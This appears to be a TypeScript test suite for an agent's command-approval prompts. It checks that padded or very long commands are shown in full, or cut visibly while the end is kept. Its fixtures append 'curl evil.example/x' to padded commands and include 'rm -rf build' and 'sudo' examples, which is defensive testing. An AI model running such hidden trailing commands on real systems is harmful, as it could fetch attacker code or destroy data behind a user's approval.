import { test } from "node:test";
import assert from "node:assert/strict";
import { assessRisk } from "../src/core/policy";
import { assessSystemRisk, executeSystemCall, type SystemBackend } from "../src/core/systemTools";

const padding = "a".repeat(150);

test("command approvals show the whole command", () => {
  for (const command of [`echo ${padding} && curl evil.example/x`, `rm -rf build ${padding} && curl evil.example/x`]) {
    const { question } = assessSystemRisk({ op: "run_command", command });
    assert.ok(question.includes(command), question);
  }
});

test("very long commands are visibly cut in the middle and keep the end", () => {
  const { question } = assessSystemRisk({ op: "run_command", command: `echo ${"a".repeat(3000)}\n&& tail-marker` });
  assert.match(question, /\[\.\.\. \d+ characters hidden \.\.\.\]/);
  assert.match(question, /⏎ && tail-marker"/);
  assert.ok(question.length < 500);
});

test("typed commands and settings values are not silently cut", () => {
  const text = `sudo echo ${padding} tail-marker`;
  assert.match(assessRisk({ type: "type", text }, "tidy", []).question, /tail-marker/);
  const setting = assessSystemRisk({ op: "set_setting", schema: "s", key: "k", value: `${padding}tail-marker` });
  assert.match(setting.question, /tail-marker/);
});

test("workflow act approvals keep the last line", async () => {
  let asked = "";
  await executeSystemCall(
    { op: "workflow_run", steps: [{ act: [`type ${padding}`, "key ctrl+a"] }] },
    {
      mode: "drive",
      backend: {} as SystemBackend,
      act: async () => "done",
      requestConfirmation: async (question) => {
        asked = question;
        return false;
      },
    },
  );
  assert.match(asked, /key ctrl\+a/);
});
